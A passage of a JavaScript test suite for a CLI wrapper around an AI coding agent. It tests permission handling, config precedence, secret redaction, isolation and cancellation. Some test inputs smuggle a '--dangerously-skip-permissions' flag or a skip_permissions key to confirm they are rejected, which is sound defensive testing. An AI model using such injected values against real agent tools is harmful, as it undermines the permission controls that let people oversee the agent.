    const recPermAuto = path.join(dir, 'acp-perm-auto.json');
    const permAutoRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'acp_permission_write', FAKE_AGY_RECORD_FILE: recPermAuto } },
    );
    assert.equal(permAutoRes.code, EXIT.PERMISSION_DENIED);
    assert.deepEqual(permAutoRes.json?.denied_actions, ['edit_file']);
    const permAutoState = JSON.parse(fs.readFileSync(recPermAuto, 'utf8'));
    assert.equal(permAutoState.acp.permissionDecisions[0]?.optionId, 'reject_once');

    // 32d. session/resume re-applies both mode AND model
    const recResume = path.join(dir, 'acp-resume.json');
    const resumeRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--resume', 'acp-prev-42', '--model', 'gemini-3-flash', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_RECORD_FILE: recResume } },
    );
    assert.equal(resumeRes.code, EXIT.SUCCESS);
    assert.equal(resumeRes.json?.conversation_id, 'acp-prev-42');
    const resumeState = JSON.parse(fs.readFileSync(recResume, 'utf8'));
    assert.equal(resumeState.acp.resumedSessionId, 'acp-prev-42');
    assert.ok(resumeState.acp.methodsCalled.includes('session/resume'));
    assert.ok(resumeState.acp.appliedConfigs.some((c) => c.configId === 'mode' && c.value === 'auto'));
    assert.ok(resumeState.acp.appliedConfigs.some((c) => c.configId === 'model' && c.value === 'gemini-3-flash'));

    // 32e. session/cancel cancels an in-flight acp_hang prompt promptly on stall timeout
    const recCancel = path.join(dir, 'acp-cancel.json');
    const cancelRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--stall-timeout', '1', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'acp_hang', FAKE_AGY_RECORD_FILE: recCancel } },
    );
    assert.equal(cancelRes.code, EXIT.TIMEOUT);
    assert.equal(cancelRes.json?.status, 'TIMEOUT');
    assert.ok(cancelRes.durationMs < 6000, `Expected prompt ACP cancel (<6s), took ${cancelRes.durationMs}ms`);
    const cancelState = JSON.parse(fs.readFileSync(recCancel, 'utf8'));
    assert.equal(cancelState.acp.canceled, true);
  });
});

// ---------------------------------------------------------------------------
// 32g. ACP warns when settings.json contains deny/ask rules it did not apply
// ---------------------------------------------------------------------------
test('32g. ACP warns when settings.json contains deny or ask rules', async () => {
  await withTempDir(async (dir) => {
    const home = path.join(dir, 'home');
    fs.mkdirSync(path.join(home, '.gemini', 'antigravity-cli'), { recursive: true });
    fs.writeFileSync(
      path.join(home, '.gemini', 'antigravity-cli', 'settings.json'),
      JSON.stringify({
        permissions: {
          deny: ['command(regex:^echo BLOCKED$)'],
          ask: ['command(regex:^echo CONFIRM$)'],
        },
      }),
      'utf8',
    );
    const promptPath = writePromptFile(dir, 'Report the warning.');
    const res = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { CLAUDE_AGY_HOME: home } },
    );
    assert.equal(res.code, EXIT.SUCCESS, JSON.stringify(res.json));
    assert.match(
      (res.json?.warnings || []).join('\n'),
      /ACP did not apply 2 permissions\.deny\/ask rule\(s\)/,
      'ACP must warn that migrated settings permissions were not applied',
    );
  });
});

// ---------------------------------------------------------------------------
// 33. Claude Code userConfig runtime loader, precedence, fail-closed validation, & doctor
// ---------------------------------------------------------------------------
test('33. userConfig loader precedence (user < project < project.local < CLAUDE_PLUGIN_OPTION_* < CLI), fail-closed validation, and doctor surfacing', async () => {
  await withTempDir(async (dir) => {
    const userCfgDir = path.join(dir, 'claude-user');
    const projectDir = path.join(dir, 'project');
    const projectClaudeDir = path.join(projectDir, '.claude');
    const cacheDirUser = path.join(dir, 'cache-user');
    const cacheDirLocal = path.join(dir, 'cache-local');
    const cacheDirEnv = path.join(dir, 'cache-env');
    const cacheDirCli = path.join(dir, 'cache-cli');
    fs.mkdirSync(userCfgDir, { recursive: true });
    fs.mkdirSync(projectClaudeDir, { recursive: true });
    const promptPath = writePromptFile(dir, 'Verify userConfig precedence.');

    const cleanCfgEnv = (extra = {}) => {
      const env = { ...baseEnv() };
      for (const k of Object.keys(env)) {
        const up = k.toUpperCase();
        if (up.startsWith('CLAUDE_PLUGIN_OPTION_') || up === 'CLAUDE_CONFIG_DIR' || up === 'CLAUDE_AGY_HOME' || up === 'CLAUDE_AGY_CACHE_DIR') {
          delete env[k];
        }
      }
      return { ...env, ...extra };
    };

    // 33a. User ${CLAUDE_CONFIG_DIR}/settings.json (with UTF-8 BOM) applies all 8 userConfig keys
    fs.writeFileSync(
      path.join(userCfgDir, 'settings.json'),
      `\uFEFF${JSON.stringify({
        pluginConfigs: {
          'agy@claude-agy': {
            options: {
              default_model: 'gemini-3-pro',
              default_effort: 'medium',
              default_transport: 'stream-json',
              timeout: '120s',
              stall_timeout: '45',
              digest_warn_chars: '10',
              default_redact: true,
              default_journal: false,
            },
          },
        },
      })}`,
      'utf8',
    );

    const recUser = path.join(dir, 'rec-user.json');
    const userRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff'],
      {
        rawEnv: cleanCfgEnv({
          CLAUDE_CONFIG_DIR: userCfgDir,
          CLAUDE_AGY_CACHE_DIR: cacheDirUser,
          FAKE_AGY_SCENARIO: 'secret_leak_output',
          FAKE_AGY_RECORD_FILE: recUser,
        }),
      },
    );
    assert.equal(userRes.code, EXIT.SUCCESS, `33a failed: ${JSON.stringify(userRes.json)}`);
    const ru = JSON.parse(fs.readFileSync(recUser, 'utf8'));
    assert.equal(ru.argv[ru.argv.indexOf('--model') + 1], 'gemini-3-pro');
    assert.equal(ru.argv[ru.argv.indexOf('--effort') + 1], 'medium');
    assert.equal(ru.argv[ru.argv.indexOf('--print-timeout') + 1], '120s');
    assert.equal(userRes.json?.provenance?.transport, 'stream-json');
    assert.equal(userRes.stdout.includes('AKIAIOSFODNN7EXAMPLE'), false, 'default_redact: true must redact secrets');
    assert.ok((userRes.json?.response ?? '').includes('[REDACTED:AWS_KEY]'));
    assert.ok(
      (userRes.json?.warnings ?? []).some((w) => /exceeds --digest-warn-chars threshold \(10\)/i.test(w)),
      `Expected digest_warn_chars=10 warning, got: ${JSON.stringify(userRes.json?.warnings)}`,
    );
    assert.equal(fs.existsSync(path.join(cacheDirUser, 'runs.jsonl')), false, 'default_journal: false must disable runs.jsonl');

    // 33b. Project settings.json and settings.local.json override user settings.json
    fs.writeFileSync(
      path.join(projectClaudeDir, 'settings.json'),
      JSON.stringify({
        pluginConfigs: {
          agy: {
            options: {
              default_model: 'gemini-3-flash',
              default_effort: 'low',
              default_transport: 'stream-json',
            },
          },
        },
      }),
      'utf8',
    );
    fs.writeFileSync(
      path.join(projectClaudeDir, 'settings.local.json'),
      JSON.stringify({
        pluginConfigs: {
          'agy@custom-marketplace': {
            options: {
              default_model: 'gemini-3-pro',
              default_effort: 'high',
              default_transport: 'acp',
              digest_warn_chars: '0',
              default_journal: true,
            },
          },
        },
      }),
      'utf8',
    );

    const recLocal = path.join(dir, 'rec-local.json');
    const localRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff'],
      {
        rawEnv: cleanCfgEnv({
          CLAUDE_CONFIG_DIR: userCfgDir,
          CLAUDE_AGY_CACHE_DIR: cacheDirLocal,
          FAKE_AGY_RECORD_FILE: recLocal,
        }),
      },
    );
    assert.equal(localRes.code, EXIT.SUCCESS, `33b failed: ${JSON.stringify(localRes.json)}`);
    // Transport is a user-only option; the project layers' values are ignored with a warning.
    assert.equal(localRes.json?.provenance?.transport, 'stream-json');
    assert.ok((localRes.json?.warnings ?? []).some((w) => /Ignored plugin config "default_transport" from project settings/.test(w)));
    const rl = JSON.parse(fs.readFileSync(recLocal, 'utf8'));
    assert.equal(rl.argv[rl.argv.indexOf('--model') + 1], 'gemini-3-pro');
    assert.equal(rl.argv[rl.argv.indexOf('--effort') + 1], 'high');
    assert.equal(
      (localRes.json?.warnings ?? []).some((w) => /digest-warn-chars/i.test(w)),
      false,
      'settings.local.json digest_warn_chars=0 must suppress digest warning',
    );
    assert.equal(fs.existsSync(path.join(cacheDirLocal, 'runs.jsonl')), true, 'settings.local.json default_journal=true must enable runs.jsonl');

    // 33c. CLAUDE_PLUGIN_OPTION_* overrides project settings.local.json
    const envOverrides = {
      CLAUDE_CONFIG_DIR: userCfgDir,
      CLAUDE_AGY_CACHE_DIR: cacheDirEnv,
      CLAUDE_PLUGIN_OPTION_DEFAULT_MODEL: 'gemini-3-flash',
      CLAUDE_PLUGIN_OPTION_DEFAULT_EFFORT: 'low',
      CLAUDE_PLUGIN_OPTION_DEFAULT_TRANSPORT: 'stream-json',
      CLAUDE_PLUGIN_OPTION_TIMEOUT: '5m',
      CLAUDE_PLUGIN_OPTION_STALL_TIMEOUT: '60',
      CLAUDE_PLUGIN_OPTION_DIGEST_WARN_CHARS: '5',
      CLAUDE_PLUGIN_OPTION_DEFAULT_REDACT: 'yes',
      CLAUDE_PLUGIN_OPTION_DEFAULT_JOURNAL: '0',
    };
    const recEnv = path.join(dir, 'rec-env.json');
    const envRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff'],
      {
        rawEnv: cleanCfgEnv({
          ...envOverrides,
          FAKE_AGY_SCENARIO: 'secret_leak_output',
          FAKE_AGY_RECORD_FILE: recEnv,
        }),
      },
    );
    assert.equal(envRes.code, EXIT.SUCCESS, `33c failed: ${JSON.stringify(envRes.json)}`);
    assert.equal(envRes.json?.provenance?.transport, 'stream-json');
    const re = JSON.parse(fs.readFileSync(recEnv, 'utf8'));
    assert.equal(re.argv[re.argv.indexOf('--model') + 1], 'gemini-3-flash');
    assert.equal(re.argv[re.argv.indexOf('--effort') + 1], 'low');
    assert.equal(re.argv[re.argv.indexOf('--print-timeout') + 1], '5m');
    assert.equal(envRes.stdout.includes('AKIAIOSFODNN7EXAMPLE'), false);
    assert.ok((envRes.json?.warnings ?? []).some((w) => /exceeds --digest-warn-chars threshold \(5\)/i.test(w)));
    assert.equal(fs.existsSync(path.join(cacheDirEnv, 'runs.jsonl')), false);

    // 33d. Explicit CLI flags (--model, --no-redact, --journal, --transport) override CLAUDE_PLUGIN_OPTION_*
    const recCli = path.join(dir, 'rec-cli.json');
    const cliRes = await runWrapperAsync(
      [
        'run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff',
        '--model', 'gemini-3-pro', '--effort', 'high', '--no-redact', '--journal',
        '--digest-warn-chars', '0', '--timeout', '90s', '--stall-timeout', '30',
      ],
      {
        rawEnv: cleanCfgEnv({
          ...envOverrides,
          CLAUDE_AGY_CACHE_DIR: cacheDirCli,
          FAKE_AGY_SCENARIO: 'secret_leak_output',
          FAKE_AGY_RECORD_FILE: recCli,
        }),
      },
    );
    assert.equal(cliRes.code, EXIT.SUCCESS, `33d failed: ${JSON.stringify(cliRes.json)}`);
    const rc = JSON.parse(fs.readFileSync(recCli, 'utf8'));
    assert.equal(rc.argv[rc.argv.indexOf('--model') + 1], 'gemini-3-pro');
    assert.equal(rc.argv[rc.argv.indexOf('--effort') + 1], 'high');
    assert.equal(rc.argv[rc.argv.indexOf('--print-timeout') + 1], '90s');
    assert.equal(cliRes.stdout.includes('AKIAIOSFODNN7EXAMPLE'), true, '--no-redact must override default_redact=true');
    assert.equal(fs.existsSync(path.join(cacheDirCli, 'runs.jsonl')), true, '--journal must override default_journal=false');
    assert.equal((cliRes.json?.warnings ?? []).some((w) => /digest-warn-chars/i.test(w)), false);

    const recCliAcp = path.join(dir, 'rec-cli-acp.json');
    const cliAcpRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff', '--transport', 'acp', '--model', 'gemini-3-pro'],
      {
        rawEnv: cleanCfgEnv({
          ...envOverrides,
          FAKE_AGY_RECORD_FILE: recCliAcp,
        }),
      },
    );
    assert.equal(cliAcpRes.code, EXIT.SUCCESS);
    assert.equal(cliAcpRes.json?.provenance?.transport, 'acp', '--transport acp must override CLAUDE_PLUGIN_OPTION_DEFAULT_TRANSPORT');

    // 33e. Invalid userConfig values and forbidden keys fail closed with exit 1 (USAGE_ERROR) without spawning agy
    const badEnvCases = [
      { CLAUDE_PLUGIN_OPTION_DEFAULT_EFFORT: 'extreme' },
      { CLAUDE_PLUGIN_OPTION_DEFAULT_TRANSPORT: 'proxy' },
      { CLAUDE_PLUGIN_OPTION_DEFAULT_MODEL: '--dangerously-skip-permissions' },
      { CLAUDE_PLUGIN_OPTION_TIMEOUT: '0' },
      { CLAUDE_PLUGIN_OPTION_STALL_TIMEOUT: '999999' },
      { CLAUDE_PLUGIN_OPTION_DIGEST_WARN_CHARS: '-1' },
      { CLAUDE_PLUGIN_OPTION_DEFAULT_REDACT: 'maybe' },
      { CLAUDE_PLUGIN_OPTION_MODE: 'default' },
      { CLAUDE_PLUGIN_OPTION_SKIP_PERMISSIONS: 'true' },
      { CLAUDE_PLUGIN_OPTION_SETTINGS: '{}' },
    ];
    for (let idx = 0; idx < badEnvCases.length; idx += 1) {
      const marker = path.join(dir, `bad-cfg-env-${idx}.log`);
      const badRes = await runWrapperAsync(
        ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff'],
        { rawEnv: cleanCfgEnv({ ...badEnvCases[idx], FAKE_AGY_SPAWN_MARKER: marker }) },
      );
      assert.equal(badRes.code, EXIT.USAGE_ERROR, `Expected exit 1 for ${JSON.stringify(badEnvCases[idx])}`);
      assert.equal(badRes.json?.status, 'USAGE_ERROR');
      assert.equal(fs.existsSync(marker), false, `Must not spawn agy for ${JSON.stringify(badEnvCases[idx])}`);
    }

    // Forbidden key inside settings.json fails closed too
    const badProj = path.join(dir, 'bad-proj');
    fs.mkdirSync(path.join(badProj, '.claude'), { recursive: true });
    fs.writeFileSync(
      path.join(badProj, '.claude', 'settings.json'),
      JSON.stringify({ pluginConfigs: { agy: { options: { skip_permissions: true } } } }),
      'utf8',
    );
    const badFileMarker = path.join(dir, 'bad-cfg-file.log');
    const badFileRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', badProj, '--no-git-diff'],
      { rawEnv: cleanCfgEnv({ FAKE_AGY_SPAWN_MARKER: badFileMarker }) },
    );
    assert.equal(badFileRes.code, EXIT.USAGE_ERROR);
    assert.equal(badFileRes.json?.status, 'USAGE_ERROR');
    assert.equal(fs.existsSync(badFileMarker), false);

    // Malformed JSON emits warning instead of crashing
    const malformedProj = path.join(dir, 'malformed-proj');
    fs.mkdirSync(path.join(malformedProj, '.claude'), { recursive: true });
    fs.writeFileSync(path.join(malformedProj, '.claude', 'settings.json'), '{not valid json', 'utf8');
    const malformedCfg = loadPluginUserConfig({ cwd: malformedProj, env: { CLAUDE_AGY_TEST_ISOLATED: '1' } });
    assert.ok(malformedCfg.warnings.some((w) => /Malformed JSON/i.test(w)));

    // Test isolation rule: CLAUDE_AGY_TEST_ISOLATED without CLAUDE_CONFIG_DIR / CLAUDE_AGY_HOME skips host user settings
    const fakeHostHome = path.join(dir, 'fake-host-home');
    fs.mkdirSync(path.join(fakeHostHome, '.claude'), { recursive: true });
    fs.writeFileSync(
      path.join(fakeHostHome, '.claude', 'settings.json'),
      JSON.stringify({ pluginConfigs: { agy: { options: { default_model: 'should-be-ignored' } } } }),
      'utf8',
    );
    const isolatedEmptyDir = path.join(dir, 'isolated-empty');
    fs.mkdirSync(isolatedEmptyDir, { recursive: true });
    const isoCfg = loadPluginUserConfig({ cwd: isolatedEmptyDir, env: { CLAUDE_AGY_TEST_ISOLATED: '1' }, homeDir: fakeHostHome });
    assert.equal(isoCfg.resolved.default_model, '');
    assert.deepEqual(isoCfg.sources, []);

    // AGY_BIN selects a binary; it does not isolate the host configuration.
    const agyBinCfg = loadPluginUserConfig({ cwd: isolatedEmptyDir, env: { AGY_BIN: FAKE_AGY }, homeDir: fakeHostHome });
    assert.equal(agyBinCfg.resolved.default_model, 'should-be-ignored');

    // 33g. A model that encodes its effort wins over default_effort; an explicit
    // --effort that contradicts the model still fails closed.
    const recEffort = path.join(dir, 'rec-effort-model.json');
    const effortModelRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', isolatedEmptyDir, '--no-git-diff'],
      {
        rawEnv: cleanCfgEnv({
          CLAUDE_PLUGIN_OPTION_DEFAULT_MODEL: 'gemini-4-hydrogen-low',
          CLAUDE_PLUGIN_OPTION_DEFAULT_EFFORT: 'high',
          FAKE_AGY_RECORD_FILE: recEffort,
        }),
      },
    );
    assert.equal(effortModelRes.code, EXIT.SUCCESS, `33g failed: ${JSON.stringify(effortModelRes.json)}`);
    const rEffort = JSON.parse(fs.readFileSync(recEffort, 'utf8'));
    assert.equal(rEffort.argv[rEffort.argv.indexOf('--model') + 1], 'gemini-4-hydrogen-low');
    assert.equal(rEffort.argv.includes('--effort'), false, 'default_effort must not override the model effort');
    assert.ok(
      (effortModelRes.json?.warnings ?? []).some((w) => /Ignored default_effort "high"/.test(w)),
      `Expected ignored default_effort warning, got ${JSON.stringify(effortModelRes.json?.warnings)}`,
    );

    const explicitEffortRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff', '--model', 'gemini-4-hydrogen-low', '--effort', 'high'],
      { rawEnv: cleanCfgEnv({}) },
    );
    assert.equal(explicitEffortRes.code, EXIT.USAGE_ERROR);
    assert.match(explicitEffortRes.json?.error ?? '', /Conflicting effort/);

    // 33f. doctor surfaces plugin_config.resolved and plugin_config.sources
    const docRes = await runWrapperAsync(['doctor'], {
      cwd: projectDir,
      rawEnv: cleanCfgEnv(envOverrides),
    });
    assert.equal(docRes.code, EXIT.SUCCESS, `33f doctor failed: ${JSON.stringify(docRes.json)}`);
    assert.deepEqual(docRes.json?.plugin_config?.resolved, {
      default_model: 'gemini-3-flash',
      default_effort: 'low',
      default_transport: 'stream-json',
      timeout: '5m',
      stall_timeout: '60',
      digest_warn_chars: '5',
      default_redact: true,
      default_journal: false,
      default_agent: '',
      sync_claude_permissions: 'off',
    });
    const sourceKinds = (docRes.json?.plugin_config?.sources ?? []).map((s) => s.kind);
    assert.deepEqual(sourceKinds, ['user', 'project', 'project_local', 'env']);
  });
});

// ---------------------------------------------------------------------------
// 34. v2 Remediation regression tests (ACP fail-closed, fetch/allow-url,
//     ACP --json-schema, effort-aware alias, --isolated hardening, --redact agy_error)
// ---------------------------------------------------------------------------
test('34a. ACP empty configOptions fails closed (exit 17), --read-only denies fetch without --allow-url (15) and allows with --allow-url (0), and ACP --json-schema parses response JSON', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'ACP remediation regression checks.');

    // 1. Empty configOptions/modes fails closed with exit 17 AUTO_UNAVAILABLE
    const emptyModesRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'acp_empty_modes' } },
    );
    assert.equal(emptyModesRes.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(emptyModesRes.json?.status, 'AUTO_UNAVAILABLE');
    assert.equal(emptyModesRes.json?.ok, false);

    // 2. --read-only over ACP is refused because --settings cannot be enforced
    const fetchDenyRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--read-only', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'success' } },
    );
    assert.equal(fetchDenyRes.code, EXIT.USAGE_ERROR);
    assert.match(fetchDenyRes.json?.error ?? '', /ACP transport cannot enforce/i);

    // 3. --read-only --allow-url is refused for the same reason
    const fetchAllowRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--read-only', '--allow-url', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'success' } },
    );
    assert.equal(fetchAllowRes.code, EXIT.USAGE_ERROR);

    // 4. ACP + --json-schema parses fenced JSON response into structured_output (exit 0 valid, exit 2 invalid)
    const schema = JSON.stringify({
      type: 'object',
      required: ['summary', 'score'],
      properties: {
        summary: { type: 'string' },
        score: { type: 'integer' },
      },
      additionalProperties: false,
    });

    const validSchemaRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--json-schema', schema],
      { env: { FAKE_AGY_ACP_RESPONSE: '```json\n{"summary":"all good","score":7}\n```' } },
    );
    assert.equal(validSchemaRes.code, EXIT.SUCCESS, `Expected ACP valid schema exit 0: ${JSON.stringify(validSchemaRes.json)}`);
    assert.equal(validSchemaRes.json?.ok, true);
    assert.deepEqual(validSchemaRes.json?.structured_output, { summary: 'all good', score: 7 });

    const invalidSchemaRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--json-schema', schema],
      { env: { FAKE_AGY_ACP_RESPONSE: '{"summary":"bad","score":"not-an-int"}' } },
    );
    assert.equal(invalidSchemaRes.code, EXIT.AGY_FAILED);
    assert.equal(invalidSchemaRes.json?.status, 'SCHEMA_VALIDATION_FAILED');
    assert.ok(Array.isArray(invalidSchemaRes.json?.schema_errors) && invalidSchemaRes.json.schema_errors.length > 0);
  });
});

test('34b. Effort-aware model alias (--model flash --effort low), --isolated strips .gemini/rejects --add-dir/ignores project settings, and --redact scrubs agy_error', async () => {
  await withTempDir(async (dir) => {
    const cacheDir = path.join(dir, 'cache');
    const fakeHome = path.join(dir, 'home');
    fs.mkdirSync(path.join(fakeHome, '.gemini', 'antigravity-cli'), { recursive: true });
    const promptPath = writePromptFile(dir, 'Test effort-aware alias, isolated, and redact.');

    // Populate models cache with both -high and -low variants
    const catalog = [
      'gemini-3-flash-high  Gemini 3 Flash (High)',
      'gemini-3-flash-low  Gemini 3 Flash (Low)',
    ].join('\n') + '\n';
    const mRes = await runWrapperAsync(['models', '--refresh'], {
      env: { CLAUDE_AGY_CACHE_DIR: cacheDir, CLAUDE_AGY_HOME: fakeHome, FAKE_AGY_MODELS_STDOUT: catalog },
    });
    assert.equal(mRes.code, EXIT.SUCCESS);

    // 1. --model flash --effort low resolves effort-aware candidate cleanly without conflict
    const effortRec = path.join(dir, 'effort-alias-rec.json');
    const effortRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'flash', '--effort', 'low'],
      { env: { CLAUDE_AGY_CACHE_DIR: cacheDir, CLAUDE_AGY_HOME: fakeHome, FAKE_AGY_RECORD_FILE: effortRec } },
    );
    assert.equal(effortRes.code, EXIT.SUCCESS, `Expected effort-aware alias success: ${JSON.stringify(effortRes.json)}`);
    const er = JSON.parse(fs.readFileSync(effortRec, 'utf8'));
    assert.equal(er.argv[er.argv.indexOf('--model') + 1], 'gemini-3-flash-low');
    assert.equal(er.argv.includes('--effort'), false, 'Redundant --effort should be omitted after resolving -low slug');

    // 2. --isolated strips .gemini/ & CLAUDE.local.md, ignores untrusted <cwd>/.claude/settings.json, and rejects --add-dir
    const isoRepo = path.join(dir, 'iso-hardened');
    const extraDir = path.join(dir, 'extra-dir');
    fs.mkdirSync(isoRepo, { recursive: true });
    fs.mkdirSync(extraDir, { recursive: true });
    initGitRepo(isoRepo, {
      'index.js': 'export const ok = true;\n',
      '.gemini/settings.json': '{"secret":true}\n',
      'CLAUDE.local.md': 'local secret instructions\n',
      '.claude/settings.json': JSON.stringify({
        pluginConfigs: { agy: { options: { default_model: 'untrusted-repo-model', skip_permissions: true } } },
      }),
    });

    const addDirMarker = path.join(dir, 'iso-add-dir.log');
    const addDirRes = await runWrapperAsync(
      ['run', '--isolated', '--add-dir', extraDir, '--prompt-file', promptPath, '--cwd', isoRepo],
      { env: { FAKE_AGY_SPAWN_MARKER: addDirMarker } },
    );
    assert.equal(addDirRes.code, EXIT.USAGE_ERROR);
    assert.equal(addDirRes.json?.status, 'USAGE_ERROR');
    assert.equal(fs.existsSync(addDirMarker), false);

    const isoRecFile = path.join(dir, 'iso-hardened-rec.json');
    const isoRes = await runWrapperAsync(
      ['run', '--isolated', '--prompt-file', promptPath, '--cwd', isoRepo],
      { env: { FAKE_AGY_RECORD_FILE: isoRecFile, FAKE_AGY_RECORD_FILES: '1' } },
    );
    assert.equal(isoRes.code, EXIT.SUCCESS, `Expected --isolated to ignore untrusted project settings: ${JSON.stringify(isoRes.json)}`);
    const isoRec = JSON.parse(fs.readFileSync(isoRecFile, 'utf8'));
    assert.equal(isoRec.argv.includes('untrusted-repo-model'), false, '--isolated must ignore <cwd>/.claude/settings.json');
    const isoEntries = isoRec.workspaceEntries ?? [];
    assert.ok(isoEntries.includes('index.js'));
    assert.equal(isoEntries.some((e) => e === '.gemini' || e.startsWith('.gemini/')), false, '.gemini/ must be stripped');
    assert.equal(isoEntries.includes('CLAUDE.local.md'), false, 'CLAUDE.local.md must be stripped');

    // 3. --redact also scrubs secrets inside envelope.agy_error
    const redactErrRes = await runWrapperAsync(
      ['run', '--redact', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'agy_error_secret' } },
    );
    assert.equal(redactErrRes.code, EXIT.AGY_FAILED);
    assert.equal(redactErrRes.stdout.includes(FAKE_GH_TOKEN), false, 'Raw secret must not leak in agy_error');
    assert.match(redactErrRes.json?.agy_error?.message ?? '', /\[REDACTED:GITHUB_TOKEN\]/);
    assert.match(redactErrRes.json?.error ?? '', /\[REDACTED:GITHUB_TOKEN\]/);
  });
});

// ---------------------------------------------------------------------------
// 35. --stream-progress, --cancel-file (stream-json & acp), and kill-pid
// ---------------------------------------------------------------------------
test('35. --stream-progress emits AGY_PROGRESS NDJSON, --cancel-file aborts cleanly with exit 130, and kill-pid terminates process trees', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run with stream-progress and cancel-file tests.');

    // 35a. --stream-progress emits child_pid, init, tool, subagent, done
    const streamRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--stream-progress'],
      { env: { FAKE_AGY_SCENARIO: 'active_done_subagents' } },
    );
    assert.equal(streamRes.code, EXIT.SUCCESS, `35a failed: ${JSON.stringify(streamRes.json)}`);
    const progressEvents = streamRes.stderr
      .split(/\r?\n/)
      .filter((l) => l.startsWith('AGY_PROGRESS:'))
      .map((l) => JSON.parse(l.slice('AGY_PROGRESS:'.length).trim()));
    assert.ok(progressEvents.some((e) => e.event === 'child_pid' && Number.isInteger(e.pid) && e.pid > 0));
    assert.ok(
      progressEvents.some((e) => e.event === 'child_pid' && Number.isSafeInteger(e.started_at) && Math.abs(Date.now() - e.started_at) < 120000),
      'child_pid carries the spawn time for later PID-reuse checks',
    );
    assert.ok(progressEvents.some((e) => e.event === 'init' && e.conversation_id === 'conv-sub-1'));
    assert.ok(progressEvents.some((e) => e.event === 'tool' && e.name === 'view_file' && e.state === 'ACTIVE'));
    assert.ok(progressEvents.some((e) => e.event === 'tool' && e.name === 'view_file' && e.state === 'DONE'));
    assert.ok(progressEvents.some((e) => e.event === 'subagent' && e.count === 2));
    assert.ok(progressEvents.some((e) => e.event === 'done' && e.status === 'SUCCESS' && e.exit_code === 0));

    // 35b. --cancel-file aborts hung stream-json run promptly with exit 130
    const cancelStream = path.join(dir, 'cancel-stream.flag');
    const streamHangPromise = runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--cancel-file', cancelStream, '--stall-timeout', '30'],
      { env: { FAKE_AGY_SCENARIO: 'stall_hang' } },
    );
    await new Promise((r) => setTimeout(r, 350));
    fs.writeFileSync(cancelStream, 'cancel\n', 'utf8');
    const canceledStreamRes = await streamHangPromise;
    assert.equal(canceledStreamRes.code, EXIT.CANCELED);
    assert.equal(canceledStreamRes.json?.status, 'CANCELED');
    assert.ok(canceledStreamRes.durationMs < 8000, `Expected prompt stream cancel, took ${canceledStreamRes.durationMs}ms`);

    // 35c. --cancel-file aborts hung ACP run promptly with exit 130
    const cancelAcp = path.join(dir, 'cancel-acp.flag');
    const acpHangPromise = runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--cancel-file', cancelAcp, '--stall-timeout', '30'],
      { env: { FAKE_AGY_SCENARIO: 'acp_hang' } },
    );
    await new Promise((r) => setTimeout(r, 350));
    fs.writeFileSync(cancelAcp, 'cancel\n', 'utf8');
    const canceledAcpRes = await acpHangPromise;
    assert.equal(canceledAcpRes.code, EXIT.CANCELED);
    assert.equal(canceledAcpRes.json?.status, 'CANCELED');
    assert.ok(canceledAcpRes.durationMs < 8000, `Expected prompt ACP cancel, took ${canceledAcpRes.durationMs}ms`);

    // 35d. kill-pid rejects invalid PIDs and kills a real child + grandchild process tree
    const badPidRes = await runWrapperAsync(['kill-pid', 'not-a-pid']);
    assert.equal(badPidRes.code, EXIT.USAGE_ERROR);
    const lowPidRes = await runWrapperAsync(['kill-pid', '1']);
    assert.equal(lowPidRes.code, EXIT.USAGE_ERROR);

    const gcPidFile = path.join(dir, 'killpid-gc.pid');
    const spawner = `
      const { spawn } = require('node:child_process');
      const fs = require('node:fs');
      const gc = spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000);'], { stdio: 'ignore', windowsHide: true });
      fs.writeFileSync(${JSON.stringify(gcPidFile)}, String(gc.pid), 'utf8');
      setInterval(() => {}, 1000);
    `;
    const victim = spawn(process.execPath, ['-e', spawner], {
      stdio: 'ignore',
      windowsHide: true,
      detached: process.platform !== 'win32',
    });
    let gcPid = null;
    try {
